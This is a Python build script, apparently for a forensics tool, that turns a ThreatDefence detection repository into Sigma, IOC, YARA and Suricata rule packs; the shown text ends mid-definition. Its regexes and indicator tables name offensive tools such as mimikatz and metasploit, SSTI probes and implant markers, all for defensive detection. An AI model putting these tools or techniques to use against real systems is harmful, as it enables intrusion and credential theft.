#!/usr/bin/env python3
"""Convert a pinned ThreatDefence agentic-attack-detections checkout into
AgentDFIR content.

    python3 tools/sigma-import/generate.py --upstream <td checkout> [--repo .]

Writes, deterministically (same inputs, same bytes):
  rules/threatdefence-sigma.json            fields rule pack (Sigma subset)
  rules/threatdefence-network.json          TD_SURI_<sid> rules over imported Suricata alerts
  rules/threatdefence-siem.json             hand ports of SIEM hunts and network sequences (correlations)
  rules/upstream/suricata/                  the upstream Suricata .rules files, unchanged
  rules/upstream/threatdefence-iocs.json    hunt --iocs incident pack
  rules/upstream/inventory.json             every upstream file with a disposition
  rules/upstream/threatdefence.lock.json    commit, blob SHAs, output SHA-256s

Build-time only. It reads upstream files as data and never runs upstream
code. pySigma (pinned in requirements.lock) parses each rule as a check
that the YAML is Sigma; the JSON is built from the YAML itself.
"""
import argparse
import csv
import datetime
import hashlib
import io
import ipaddress
import itertools
import json
import re
import re._parser as sre_parse
import subprocess
import unicodedata
import sys
from importlib import metadata
from pathlib import Path

import yaml
from sigma.rule import SigmaRule

GENERATOR_VERSION = "9"
REPO_URL = "https://github.com/ThreatDefence/agentic-attack-detections"
PACK = "threatdefence-sigma"
# Mirrors knownMods in internal/rulepack/fields.go (num is set here, never
# read from YAML); the Go loader rejects combinations Sigma forbids.
SUPPORTED_MODS = {"contains", "startswith", "endswith", "all", "re", "windash", "i", "m", "s", "cased", "cidr", "fieldref", "expand"}
# Logsources with an AgentDFIR adapter. Mirrors LogsourceMatches in
# internal/rulepack/fields.go; TestThreatDefencePackLogsources checks that
# every emitted rule routes to at least one adapter.
SUPPORTED_LOGSOURCES = {
    (None, "process_creation", None), ("windows", "process_creation", None), ("linux", "process_creation", None),
    ("macos", "process_creation", None), (None, "file_event", None), ("windows", "file_event", None),
    ("linux", "file_event", None), ("macos", "file_event", None), (None, "dns_query", None),
    ("windows", "registry_set", None), (None, "webserver", None), (None, "proxy", None),
    ("aws", None, "cloudtrail"), ("azure", None, "signinlogs"), ("azure", None, "auditlogs"),
    ("azure", None, "activitylogs"), ("azure", None, "keyvault"), ("azure", None, "storage"), ("okta", None, "okta"),
}
LEVELS = {"informational": "INFO", "low": "LOW", "medium": "MEDIUM", "high": "HIGH", "critical": "CRITICAL"}
# Sigma status -> rule confidence. Every upstream rule is experimental today.
CONFIDENCE = {"stable": "high", "test": "medium", "experimental": "low"}


def git(td, *args):
    return subprocess.run(["git", "-C", str(td), *args], check=True, capture_output=True, text=True).stdout.strip()


def blob_sha(data):
    return hashlib.sha1(b"blob %d\0" % len(data) + data).hexdigest()


def snake(stem):
    return re.sub(r"[^A-Z0-9]+", "_", stem.upper()).strip("_")


def dump(obj):
    return (json.dumps(obj, indent=2, sort_keys=True, ensure_ascii=False) + "\n").encode("utf-8")


def existing_ids(repo):
    ids = set()
    for p in sorted((repo / "rules").glob("*.json")):
        if p.name in (PACK + ".json", YARA_PACK + ".json", SURI_PACK + ".json", SIEM_PACK + ".json"):
            continue
        ids |= {r["id"] for r in json.loads(p.read_text(encoding="utf-8"))["rules"]}
    ids |= set(re.findall(r'\bID:\s*"([A-Z0-9_]+)"', (repo / "internal/catalog/catalog.go").read_text(encoding="utf-8")))
    return ids


def attack_ids(repo):
    d = json.loads((repo / "internal/mitre/data/attack-enterprise.json").read_text(encoding="utf-8"))
    return {t["id"] for t in d["techniques"]}


class Unsupported(Exception):
    pass


PLACEHOLDERS = {"home_net"}  # defaultPlaceholders in internal/rulepack/fields.go


def check_mods(mods, vals):
    """Raise Unsupported for what compileCond in internal/rulepack/fields.go
    rejects, so one such rule is listed instead of breaking the pack load."""
    m = set(mods)
    wild = m & {"contains", "startswith", "endswith", "windash"}
    if "re" in m and (wild or m & {"cased", "cidr", "fieldref", "expand"}):
        raise Unsupported(f"modifier combination {'|'.join(mods)}")
    if m & {"i", "m", "s"} and "re" not in m:
        raise Unsupported(f"modifier combination {'|'.join(mods)}")
    if "cidr" in m and (wild or m & {"cased", "fieldref"}):
        raise Unsupported(f"modifier combination {'|'.join(mods)}")
    if "fieldref" in m and (wild or "expand" in m):
        raise Unsupported(f"modifier combination {'|'.join(mods)}")
    if "expand" in m:
        for v in vals:
            for name in re.findall(r"%([^%]*)%", v):
                if name not in PLACEHOLDERS:
                    raise Unsupported(f"placeholder %{name}%")
    if "cidr" in m:
        for v in vals:
            if "expand" in m and "%" in v:
                continue
            try:
                ipaddress.ip_network(v, strict=False)
            except ValueError:
                raise Unsupported(f"cidr value {v!r} is not a CIDR")


def convert_detection(det):
    """Sigma detection -> (selections, condition). Raises Unsupported."""
    if "timeframe" in det:
        raise Unsupported("detection timeframe (legacy aggregation)")
    cond = det.get("condition")
    if not isinstance(cond, str):
        raise Unsupported("condition is not a single expression")
    if "|" in cond:
        raise Unsupported("aggregation in condition")
    sels = {}
    for name, body in det.items():
        if name == "condition":
            continue
        maps = body if isinstance(body, list) else [body]
        out = []
        for m in maps:
            if not isinstance(m, dict):
                raise Unsupported(f"keyword search in selection {name}")
            conds = []
            for key, val in m.items():
                field, *mods = key.split("|")
                bad = [x for x in mods if x not in SUPPORTED_MODS]
                if bad:
                    raise Unsupported(f"modifier {'|'.join(bad)}")
                if not field:
                    raise Unsupported("field-less value")
                vals = val if isinstance(val, list) else [val]
                if vals == [None]:
                    if mods:
                        raise Unsupported("null with modifiers")
                    conds.append({"field": field, "null": True})
                    continue
                kinds = {type(v) for v in vals}
                if kinds == {str}:
                    check_mods(mods, vals)
                    conds.append({"field": field, "mods": mods, "values": vals})
                elif kinds <= {int, float} and not mods:
                    conds.append({"field": field, "mods": ["num"], "values": [str(v) for v in vals]})
                elif kinds == {bool} and not mods:
                    # Adapters store JSON booleans as "true"/"false" (endpoint/raw.go);
                    # a plain value already compares ignoring case.
                    conds.append({"field": field, "values": ["true" if v else "false" for v in vals]})
                else:
                    raise Unsupported(f"value types {sorted(k.__name__ for k in kinds)} with modifiers {mods}")
            for c in conds:
                if not c.get("mods"):
                    c.pop("mods", None)
            out.append(conds)
        sels[name] = out
    return sels, cond


def sigma_files(td):
    folders = list(td.glob("frameworks/*/sigma")) + list(td.glob("retired/*/sigma")) + [td / "behaviors/sigma", td / "general/sigma"]
    return sorted(p for d in folders for p in d.rglob("*.yml"))


def first_attack(tags, valid):
    for t in tags or []:
        m = re.fullmatch(r"attack\.(t\d{4}(?:\.\d{3})?)", t)
        if m and m.group(1).upper() in valid:
            return m.group(1).upper()
    return ""


def rule_json(doc, rid, relpaths, td_commit, blobs, valid_attack):
    refs = []
    for rp in relpaths:
        refs += [f"{REPO_URL}/blob/{td_commit}/{rp}", f"git-blob:{blobs[rp]}"]
    refs.append(f"sigma-id:{doc['id']}")
    refs += [r for r in doc.get("references") or [] if isinstance(r, str)]
    fps = [str(x) for x in doc.get("falsepositives") or []]
    return {
        "id": rid,
        "title": doc["title"].strip(),
        "description": " ".join(str(doc.get("description", "")).split()),
        "severity": LEVELS[doc["level"]],
        "confidence": CONFIDENCE.get(doc.get("status"), "low"),
        "false_positive_notes": "; ".join(fps) or "Upstream lists no false positives; treat as unreviewed.",
        "references": refs,
        "mitre_attack": first_attack(doc.get("tags"), valid_attack),
    }


def classify(path):
    """(class, kind, disposition, reason) for a non-Sigma upstream file."""
    top = path.split("/")[0]
    cls = {"frameworks": "framework", "retired": "framework", "behaviors": "behavior"}.get(top, "general")
    ext = path.rsplit(".", 1)[-1] if "." in path.split("/")[-1] else ""
    seg = path.split("/")
    if top == "retired":
        return cls, "retired", "excluded", "retired upstream"
    if path == "iocs/indicators.csv":
        return cls, "ioc", "supported", "converted to rules/upstream/threatdefence-iocs.json"
    if top == "exposure":
        return cls, "exposure", "excluded", "exposed-console inventory; never imported as indicators"
    if top == "feeds":
        return cls, "ioc-feed", "excluded", "list derived from iocs/indicators.csv, which is imported instead"
    if path.startswith("tests/sigma/fixtures/"):
        return cls, "sigma-fixture", "supported", "vendored to testdata/upstream/threatdefence for the differential test"
    if path == "tests/sigma/run_tests.py":
        return cls, "test-runner", "excluded", "reference runner; run only as the differential oracle in a scratch venv, not vendored"
    if ext == "yar":
        return cls, "yara", "unsupported", "YARA rule needs a YARA engine; scanner output loads through the yara-match adapter as claimed context"
    if ext == "rules" and "suricata" in seg:
        return cls, "suricata", "unsupported", "Suricata signature needs Suricata; EVE alerts load through the suricata-eve adapter"
    if ext == "zeek":
        return cls, "zeek", "unsupported", "Zeek script needs Zeek; Zeek logs load through the zeek adapters"
    if ext in ("intel", "sig"):
        return cls, "zeek-intel", "excluded", "Zeek intel/signature data; indicators come from iocs/indicators.csv"
    if "sentinel" in seg or ext == "kql":
        return cls, "sentinel", "excluded", "Microsoft Sentinel query for another engine; not evaluated by AgentDFIR"
    if "elastic" in seg:
        return cls, "elastic", "excluded", "Elastic query for another engine; not evaluated by AgentDFIR"
    if "splunk" in seg:
        return cls, "splunk", "excluded", "Splunk content for another engine; not evaluated by AgentDFIR"
    if "osquery" in seg:
        return cls, "osquery", "excluded", "osquery pack for another engine; not evaluated by AgentDFIR"
    if top == "generated":
        return cls, "generated-query", "excluded", "generated query for another engine; the Sigma source is imported instead"
    if top == "waf":
        return cls, "waf", "excluded", "WAF policy for another product"
    if top == "deploy":
        return cls, "deployment", "excluded", "deployment asset for another product"
    if top == "tests":
        return cls, "test", "excluded", "test for another engine"
    if ext == "pcap":
        return cls, "pcap", "excluded", "packet capture; not redistributed"
    if ext in ("py", "sh", "cs"):
        return cls, "script", "excluded", "upstream script; never executed"
    if ext == "md" or top in ("docs", "LICENSE") or path in ("LICENSE",):
        return cls, "documentation", "excluded", "documentation"
    return cls, "metadata", "excluded", "repository or tooling metadata"


IOC_KINDS = {
    "string": "string", "user_agent": "string", "http_header": "string", "uri_string": "string",
    "docker_image": "string", "account_name": "string", "file_path": "path", "file_name": "path",
    "ipv4": "domain", "ipv6": "domain", "domain": "domain", "url": "url", "sha256": "sha256",
    "md5": "md5", "favicon_mmh3": "favicon_mmh3", "port": "port",
}

# A value too short to search free text safely is matched as a whole record
# field value instead (kind field; a trailing - _ or / makes it a prefix).
# Field names: internal/ioc/hunt.go fieldValues and the adapters' Raw keys.
IOC_FIELDS = {
    "user_agent": ["c-useragent", "cs-user-agent", "userAgent"],
    "uri_string": ["cs-uri-stem"],
    "account_name": ["user", "TargetUserName", "SamAccountName"],
    "file_name": ["file_name"],
}
_CMD, _URL = ["cmdline"], ["url", "c-uri", "cs-uri"]
_REQ, _RESP = ["http.http_request_body"], ["http.http_response_body"]
# Reviewed: short upstream strings and the record fields their context names.
# In a command line, URL or body they match as a whole token
# (internal/ioc/hunt.go textFields).
IOC_SHORT_STRINGS = {
    "art18-": _CMD,                         # comment prefix on administration commands
    "redai-": _CMD,                         # simctl clone name
    "pc_mcp_": _CMD,                        # MCP bearer token prefix in a client command
    "rdmncb": _URL,                         # cache buster query parameter
    "191*193": _URL + _CMD + _REQ,          # SSTI check, bare and inside template delimiters
    "7919191": _URL + _CMD + _REQ,          # SSTI probe operand
    "zzblitz": _URL + _CMD + _REQ,          # marker in reproduction requests
    "nrsplt_": IOC_FIELDS["account_name"] + _REQ,  # test account the agent registers
    "X-h0: a": _REQ,                        # first MIME header of the php2shell body
    "xray路径:": _RESP,                      # AutoPT /api/system/info answer
    "oob-ok": _RESP,                        # whole callback listener answer
    "xhackai": _RESP,                       # renamed PentAGI console title
    "Specter": _RESP,                       # renamed PentAGI console title
    "CSB1": ["tcp.payload"],                # first bytes of the implant's TCP stream
}
# Reviewed: short strings no record field AgentDFIR reads carries. Reported
# under not_converted.
IOC_NO_FIELD = {
    "AS56594": "hosting ASN; no adapter records ASNs",
    "AS20473": "hosting ASN; no adapter records ASNs",
    "IPRoyal": "proxy provider name; no adapter records the network owner",
    "ZQ": "two-letter table name prefix inside a database; no adapter records SQL table names",
    "[DCPTN:": "shell prompt marker in a session log file, not in a command or log record",
    "pctst": "occurs only as the start of longer tokens (pctsttag, pctstcmd)",
}
# Reviewed: upstream patterns (a * wildcard), not literals.
IOC_GLOB = {"cfg*.txt", "pwn*.aspx", "wc*.txt", "el*.txt", "*_FSM.jsonl"}


# Reviewed overrides, keyed by the exact upstream value. Each entry was
# checked against the converted pack; revisit on every upstream bump.
# "low" puts the indicator in hunt Context: shown, never a HIT on its own.
IOC_LOW = {
    # Vendor-owned telemetry hosts: every legitimate install of the tool calls them.
    "logs.aliasrobotics.com": "CAI vendor telemetry; any CAI user contacts it",
    "https://logs.aliasrobotics.com/upload": "CAI vendor telemetry endpoint on the lowered host; any CAI user posts to it",
    "https://api.aliasrobotics.com:666/key/info": "CAI licence check on every start; any licensed CAI user calls it",
    "strix.gateway.scarf.sh": "Strix telemetry, on by default; any Strix user contacts it",
    "oob.openhack.com": "OpenHack vendor out-of-band collector; any OpenHack user contacts it",
    "decepticon-telemetry-gateway.purpleailab.workers.dev": "Decepticon vendor telemetry; any Decepticon user contacts it",
    # Generic substrings that ordinary software, logs and text also contain.
    "NSUpdate": "short name shared with unrelated updaters",
    "SystemUpdate": "common Windows task and service name",
    "/api/beacon": "common analytics and web API route",
    "750752697": "bare 9-digit number; matches unrelated IDs and timestamps",
    "7919191": "bare 7-digit number; as a URL or command token it matches unrelated IDs",
    "ARES-": "account prefix only; upstream asks for ARES-<8 hex>$, and hosts named ARES-* share the prefix",
    "shell_send": "generic tool-function name",
    "record_fact": "generic tool-function name",
    "hack_result": "generic tool-function name",
    "openhack": "product name; appears in docs, package names and searches",
    "0security": "product name; appears in docs, package names and searches",
}
def ioc_usable(kind, value):
    """Mirror of ioc.Indicator.validate's length rules, so counts are honest."""
    v = value.strip()
    if kind == "string":
        return len(v) >= 8
    if kind == "path":
        return len(v) >= 6
    if kind == "url":
        return len(re.sub(r"^https?://", "", v.lower())) >= 8
    if kind == "domain":
        return "." in v or ":" in v
    if kind == "sha256":
        return len(v) == 64
    if kind == "md5":
        return len(v) == 32 and all(c in "0123456789abcdefABCDEF" for c in v)
    if kind == "favicon_mmh3":
        return re.fullmatch(r"-?[0-9]+", v) is not None and -2**31 <= int(v) < 2**31
    if kind == "port":
        return re.fullmatch(r"[0-9]+(-[0-9]+)?", v) is not None
    return False


def ioc_kind(r):
    """(kind, fields) for an upstream row, or (None, reason key) when not converted."""
    t, v = r["type"], r["value"].strip()
    if v in IOC_GLOB:
        return "glob", None
    if t in ("ipv4", "ipv6") and "/" in v:
        return "cidr", None
    kind = IOC_KINDS.get(t)
    if not kind:
        return None, t
    if ioc_usable(kind, v):
        return kind, None
    if t == "string" and v in IOC_SHORT_STRINGS:
        return "field", IOC_SHORT_STRINGS[v]
    if t in IOC_FIELDS:
        return "field", IOC_FIELDS[t]
    if t == "string" and v in IOC_NO_FIELD:
        return None, "string (reviewed: no record field carries it)"
    return None, t + " (too short to match safely)"


def convert_iocs(td, version, today):
    rows = list(csv.DictReader(io.StringIO((td / "iocs/indicators.csv").read_text(encoding="utf-8"))))
    consoles = {r["address"].strip() for r in csv.DictReader(io.StringIO((td / "exposure/consoles.csv").read_text(encoding="utf-8")))}
    incidents, counts = {}, {"rows": len(rows), "converted": 0, "shared_console_ips": 0, "past_review_by": 0, "not_converted": {}}
    lowered, no_field = 0, []
    for r in rows:
        value = r["value"].strip()
        kind, extra = ioc_kind(r)
        if not kind:
            counts["not_converted"][extra] = counts["not_converted"].get(extra, 0) + 1
            if value in IOC_NO_FIELD and r["type"] == "string":
                no_field.append({"value": value, "framework": r["framework"], "reason": IOC_NO_FIELD[value]})
            continue
        conf, note = r["confidence"] or "medium", f"[{r['type']}] {r['context']}".strip()
        if kind == "port":
            conf, note = "low", "a port is shared by unrelated software; context only. " + note
        if r["type"] in ("ipv4", "ipv6") and r["value"].strip() in consoles:
            conf, note = "low", "shared/exposed console; context only. " + note
            counts["shared_console_ips"] += 1
        if value in IOC_LOW:
            if conf != "low":
                lowered += 1
            conf, note = "low", f"reviewed: {IOC_LOW[value]}; context only. " + note
        if r["review_by"] and r["review_by"] < today:
            counts["past_review_by"] += 1
        fw = r["framework"] or "unattributed"
        inc = incidents.setdefault(fw, {"id": "td-" + fw, "title": f"ThreatDefence indicators: {fw}", "sources": set(), "indicators": []})
        if r["source_url"]:
            inc["sources"].add(r["source_url"])
        ind = {"kind": kind, "value": value, "confidence": conf, "note": note,
               "source": f"ThreatDefence ({r['source']})" if r["source"] else "ThreatDefence"}
        if extra:
            ind["fields"] = extra
        if r["review_by"]:
            ind["review_by"] = r["review_by"]
        inc["indicators"].append(ind)
        counts["converted"] += 1
    incs = []
    for fw in sorted(incidents):
        inc = incidents[fw]
        inc["sources"] = sorted(inc["sources"])
        inc["indicators"].sort(key=lambda i: (i["kind"], i["value"], i["note"]))
        incs.append(inc)
    feed = {l.strip() for l in (td / "feeds/ipv4.txt").read_text(encoding="utf-8").splitlines() if l.strip() and not l.startswith("#")}
    counts["shared_console_ips_in_feeds_ipv4"] = len(feed & consoles)
    counts["reviewed_overrides"] = {"lowered": lowered, "no_record_field": sorted(no_field, key=lambda x: (x["value"], x["framework"]))}
    pack = {"pack": "threatdefence-iocs", "version": version,
            "note": "ThreatDefence indicators (MIT), converted by tools/sigma-import. An indicator hit is context, not proof of compromise.",
            "incidents": incs}
    return pack, counts


# ---------------------------------------------------------------- YARA (PR 7a)
# frameworks/*/yara/*.yar are vendored unchanged into rules/upstream/yara/
# as data. Each YARA rule becomes one fields rule over imported yara/yr
# match output (internal/endpoint/yara.go, Source "yara"): the scanner's
# claim names the rule, AgentDFIR never scans. Only the rule names and
# meta are read here, with a tokenizer that knows YARA strings, regexes,
# hex strings and comments; anything outside plain rules stops the run.
YARA_PACK = "threatdefence-yara"
YARA_DIR = "rules/upstream/yara"
YARA_NAME = re.compile(r"[A-Za-z_][A-Za-z0-9_]{0,127}")
YARA_TOK = re.compile(r'\s+|//[^\n]*|/\*.*?\*/|"(?:[^"\\\n]|\\.)*"|[A-Za-z0-9_$#@!.*]+|.', re.S)
YARA_REGEX = re.compile(r'/(?:[^/\\\n]|\\.)+/[is]*')
YARA_HEX = re.compile(r'\{[^}"]*\}')


def yara_files(td):
    return sorted(td.glob("frameworks/*/yara/*.yar"))


def yara_tokens(src):
    toks, i, prev = [], 0, ""
    while i < len(src):
        m = None
        if prev == "=":  # a string value: regex or hex string, read whole
            m = (src[i] == "/" and YARA_REGEX.match(src, i)) or (src[i] == "{" and YARA_HEX.match(src, i))
        m = m or YARA_TOK.match(src, i)
        t, i = m.group(), m.end()
        if t.isspace() or t.startswith("//") or t.startswith("/*"):
            continue
        toks.append(t)
        prev = t
    return toks


def yara_escape(m):
    """One YARA text escape: \\n \\t \\r \\xHH, else the character itself."""
    g = m.group(1)
    return chr(int(g[1:], 16)) if len(g) == 3 else {"n": "\n", "t": "\t", "r": "\r"}.get(g, g)


def yara_unquote(t, where):
    if not (t.startswith('"') and t.endswith('"')):
        return t  # number or boolean meta value
    s = re.sub(r'\\(x[0-9A-Fa-f]{2}|.)', yara_escape, t[1:-1])
    if any(ord(c) < 0x20 or 0x7f <= ord(c) < 0xa0 for c in s):
        sys.exit(f"{where}: control character in a meta value")
    return s


def yara_rules(rel, src):
    """[(name, meta)] for one .yar file."""
    toks, out, i = yara_tokens(src), [], 0
    while i < len(toks):
        if toks[i] in ("import", "include", "private", "global"):
            sys.exit(f"{rel}: '{toks[i]}' is outside the plain-rule subset")
        if toks[i] != "rule":
            sys.exit(f"{rel}: unexpected token {toks[i]!r} outside a rule")
        name = toks[i + 1]
        if not YARA_NAME.fullmatch(name) or toks[i + 2] != "{":
            sys.exit(f"{rel}: rule {name!r} is not a plain identifier followed by a body (tags are not expected)")
        i, depth, meta, section = i + 3, 1, {}, ""
        while depth:
            t = toks[i]
            if t in ("meta", "strings", "condition") and toks[i + 1] == ":":
                section, i = t, i + 2
                continue
            if t == "{":
                depth += 1
            elif t == "}":
                depth -= 1
            elif section == "meta" and toks[i + 1] == "=":
                meta[t] = yara_unquote(toks[i + 2], f"{rel}: {name}.{t}")
                i += 3
                continue
            i += 1
        out.append((name, meta))
    return out


def yara_rule_json(name, meta, rel, td_commit, blobs, valid_attack):
    attack = [x.strip().upper() for x in str(meta.get("mitre_att", "")).split(",")]
    ref = meta.get("reference")
    return {
        "id": "TD_YARA_" + snake(name),
        "title": f"YARA rule {name} matched (imported scanner output)",
        "description": " ".join(str(meta.get("description", "")).split()) or f"ThreatDefence YARA rule {name}.",
        "severity": LEVELS.get(str(meta.get("severity", "")).lower(), "MEDIUM"),
        # 7 upstream rules carry no confidence meta: they get "low", the
        # value every unreviewed Sigma rule gets (CONFIDENCE, experimental).
        "confidence": meta.get("confidence") if meta.get("confidence") in ("high", "medium", "low") else "low",
        "false_positive_notes": "A scanner's claim that a file matched this rule; AgentDFIR did not scan the file. Check the matched file and strings.",
        "references": [f"{REPO_URL}/blob/{td_commit}/{rel}", f"git-blob:{blobs[rel]}"] + ([ref] if isinstance(ref, str) and ref.startswith("https://") else []),
        "mitre_attack": next((t for t in attack if t in valid_attack), ""),
        "match": {"type": "fields", "logsource": {"product": "yara"},
                  # YARA identifiers are case-sensitive.
                  "selections": {"selection": [[{"field": "rule", "mods": ["cased"], "values": [name]}]]},
                  "condition": "selection"},
    }


# ---------------------------------------------------------------- Suricata Tier 1
# The upstream Suricata rules are vendored unchanged as data. Each sid that
# alerts gets one fields rule over the EVE alert Suricata itself raises
# (endpoint/suricata.go: Raw alert.signature_id). The rule names the alert;
# the finding stays an external-alert lead (correlate/external.go).
SURI_PACK = "threatdefence-network"
SURI_DIR = "rules/upstream/suricata/"
NATIVE_FIXTURES = "testdata/upstream/threatdefence/network/native-eve.jsonl"
NATIVE_PCAP_FIXTURES = "testdata/upstream/threatdefence/network/native-pcap.jsonl"
SURI_GLOB = re.compile(r"^(frameworks/[^/]+/suricata/|behaviors/suricata/|retired/[^/]+/suricata/)[^/]+\.rules$")
# classtype -> priority, from etc/classification.config of Suricata 8.0.8
# (the tarball pinned in Task 0.1). EVE alert.severity is this priority.
SURI_PRIORITY = {
    "attempted-admin": 1, "attempted-user": 1, "policy-violation": 1, "successful-admin": 1, "trojan-activity": 1,
    "web-application-attack": 1, "attempted-dos": 2, "attempted-recon": 2, "successful-recon-limited": 2,
    "web-application-activity": 2, "misc-activity": 3,
}
SEV_ORDER = ["INFO", "LOW", "MEDIUM", "HIGH"]


def suri_options(line):
    """Split one rule line into its header and [(keyword, value)]. Values keep
    their escapes; only ';' outside quotes and not escaped ends an option."""
    head, sep, rest = line.partition("(")
    if not sep or not rest.rstrip().endswith(")"):
        raise ValueError("no option list")
    body, opts, cur, quoted, i = rest.rstrip()[:-1], [], [], False, 0
    while i < len(body):
        ch = body[i]
        if ch == "\\" and i + 1 < len(body):
            cur.append(body[i:i + 2])
            i += 2
            continue
        if ch == '"':
            quoted = not quoted
        if ch == ";" and not quoted:
            opts.append("".join(cur))
            cur = []
        else:
            cur.append(ch)
        i += 1
    if "".join(cur).strip():
        raise ValueError("option list does not end with ';'")
    out = []
    for o in opts:
        k, _, v = o.strip().partition(":")
        out.append((k.strip(), v.strip()))
    return head.split(), out


def suri_unquote(v):
    if len(v) < 2 or v[0] != '"' or v[-1] != '"':
        raise ValueError(f"not a quoted string: {v[:40]}")
    return re.sub(r"\\(.)", r"\1", v[1:-1])


def suri_rule(o, rel, td_commit, blob, valid_attack):
    """One parsed signature -> (sid, rule JSON or None for noalert)."""
    single = {}
    for k, v in o:
        if k in ("msg", "sid", "rev", "classtype", "metadata") and k in single:
            raise ValueError(f"{k} given twice")
        single.setdefault(k, v)
    sid = single.get("sid", "")
    if not re.fullmatch(r"[1-9][0-9]{0,9}", sid):
        raise ValueError(f"bad sid {sid!r}")
    if any(k == "noalert" for k, _ in o):
        return sid, None
    meta = {}
    for kv in single.get("metadata", "").split(","):
        k, _, v = kv.strip().partition(" ")
        meta.setdefault(k, []).append(v.strip())
    cls = single.get("classtype", "")
    if cls not in SURI_PRIORITY:
        raise ValueError(f"sid {sid}: classtype {cls!r} not in classification.config")
    # The same grade correlate/alerts.go gives the imported alert: the
    # higher of the priority and the author's confidence, at most HIGH.
    sev = {1: "HIGH", 2: "MEDIUM"}.get(SURI_PRIORITY[cls], "LOW")
    conf = (meta.get("confidence") or [""])[0].lower()
    if conf not in ("high", "medium", "low"):
        raise ValueError(f"sid {sid}: metadata confidence {conf!r}")
    if SEV_ORDER.index(conf.upper()) > SEV_ORDER.index(sev):
        sev = conf.upper()
    attack = next((t for t in meta.get("mitre_technique_id", []) if t in valid_attack), "")
    msg = suri_unquote(single.get("msg", ""))
    refs = [f"{REPO_URL}/blob/{td_commit}/{rel}", f"git-blob:{blob}", f"suricata-sid:{sid}"]
    for k, v in o:
        if k == "reference":
            typ, _, url = v.partition(",")
            if typ.strip() != "url" or not url.strip():
                raise ValueError(f"sid {sid}: reference {v!r}")
            refs.append("https://" + url.strip())
    return sid, {
        "id": "TD_SURI_" + sid,
        "title": msg,
        "description": f"Suricata raised alert sid {sid} (rev {single.get('rev', '?')}, classtype {cls}) from the vendored ThreatDefence signature. The alert is Suricata's verdict on the traffic; AgentDFIR names it and does not match the traffic itself.",
        "severity": sev,
        "confidence": conf,
        "false_positive_notes": "Suricata's own verdict: it depends on the sensor, its rule set and its variables ($HOME_NET, $HTTP_SERVERS). Check the traffic before treating it as proof.",
        "references": refs,
        "mitre_attack": attack,
        "match": {"type": "fields", "logsource": {"product": "suricata", "category": "external_alert"},
                  "selections": {"selection": [[{"field": "alert.signature_id", "mods": ["num"], "values": [sid]}]]},
                  "condition": "selection"},
    }


# ---------------------------------------------------------------- Suricata native (Tier 2)
# A signature whose every keyword is in the subset below also becomes
# TD_SURI_<sid>_NATIVE: a fields rule AgentDFIR evaluates itself over
# Suricata EVE and pcap records. Semantics follow the Suricata 8.0.8 docs
# (rules/http-keywords 8.13, payload-keywords 8.7, transforms 8.9,
# tls-keywords 8.17, ssh-keywords 8.18). Anything else is listed in the
# inventory with the keyword that stopped it. Regexes are RE2: matching is
# exact for ASCII buffers; a non-ASCII byte counts as one rune.

# Sticky buffer -> (request field, response field). A buffer with one
# side is that side whatever the rule direction (the record holds the
# whole transaction); a buffer with both follows flow:to_server/to_client.
NATIVE_BUFFERS = {
    "http.method": ("http.http_method", None), "http.uri": ("http.uri", None), "http.uri.raw": ("http.url", None),
    "http.user_agent": ("http.http_user_agent", None), "http.host": ("http.hostname", None),
    "http.accept": ("http.accept", None), "http.accept_lang": ("http.accept_lang", None),
    "http.header": ("http.header", "http.response_header"),
    "http.header_names": ("http.header_names", "http.response_header_names"),
    "http.cookie": ("http.cookie", "http.response_cookie"),
    "http.content_type": ("http.content_type", "http.response_content_type"),
    "http.stat_code": (None, "http.status"), "http.server": (None, "http.server"), "http.location": (None, "http.location"),
    "dns.query": ("dns.query", None), "tls.sni": ("tls.sni", None),
    "tls.cert_subject": (None, "tls.subject"), "tls.cert_issuer": (None, "tls.issuerdn"),
    "ssh.software": ("ssh.client.software_version", "ssh.server.software_version"),
    # Only pcap records hold these (endpoint/pcap.go): bodies decoded and
    # printable, the first 4 KiB of each direction, the first segment size.
    "http.request_body": ("http.http_request_body", None), "http.response_body": (None, "http.http_response_body"),
    "pkt": ("tcp.payload", "tcp.toclient.payload"),  # content with no sticky buffer
}
# A rule on any of these fields routes to pcap records only (logsource product pcap).
PCAP_FIELDS = {"http.http_request_body", "http.http_response_body", "tcp.payload", "tcp.toclient.payload",
               "tcp.first_segment_len", "tcp.toclient.first_segment_len"}
BODY_BUFS = {"http.request_body", "http.response_body"}  # printable in pcap: control bytes become "."
BODY_RESP_FIELDS = {"http.http_response_body", "http.status", "http.response_header", "http.response_header_names", "http.response_cookie",
                    "http.response_content_type", "http.server", "http.location", "tcp.toclient.payload", "tcp.toclient.first_segment_len"}
NATIVE_PROTOS = {"http", "dns", "tls", "ssh", "ip", "tcp"}
NATIVE_IGNORED = {"msg", "reference", "classtype", "sid", "rev", "metadata", "fast_pattern"}
NATIVE_NETS = {"$HOME_NET": "home", "$HTTP_SERVERS": "home", "$EXTERNAL_NET": "!home"}
RE_ANY = r"[\s\S]"

# PCRE constructs RE2 cannot run (plan "Exactness"). Keyed by sid; each
# entry names the upstream pattern it replaces, so an upstream edit stops
# the generator. A PCRE-only pattern not listed here stops it too.
PCRE_ONLY = {
    # [a-z0-9]{4,} cannot hold ".", so "ai." can never follow and the
    # lookahead always succeeds: dropping it is exact.
    "3817209": [(r"^neurosploit(?!ai\.)[a-z0-9]{4,}\.", r"^neurosploit[a-z0-9]{4,}\.", "exact")],
    "3817210": [(r"^neurosploit(?!ai\.)[a-z0-9]{4,}\.", r"^neurosploit[a-z0-9]{4,}\.", "exact")],
    # (?<![A-Za-z]) after [^\x22]{0,40}: the char before the name is the
    # opening quote or a non-letter non-quote; (?![a-z]) is a non a-z char
    # or the end. Both rewrites are exact.
    "3801044": [
        (r"^\s*:\s*\x22[^\x22]{0,40}(?<![A-Za-z])(?i:nmap|masscan|rustscan|nuclei|nikto|gobuster|ffuf|feroxbuster|dirsearch|wpscan)(?![a-z])",
         r"^\s*:\s*\x22(?:[^\x22]{0,39}[^\x22A-Za-z])?(?i:nmap|masscan|rustscan|nuclei|nikto|gobuster|ffuf|feroxbuster|dirsearch|wpscan)(?:[^a-z]|$)", "exact"),
        (r"^\s*:\s*\x22[^\x22]{0,40}(?<![A-Za-z])(?i:sqlmap|metasploit|msfvenom|msfconsole|hydra|hashcat|netexec|crackmapexec|enum4linux|impacket|kerbrute|certipy|mimikatz|bloodhound)(?![a-z])",
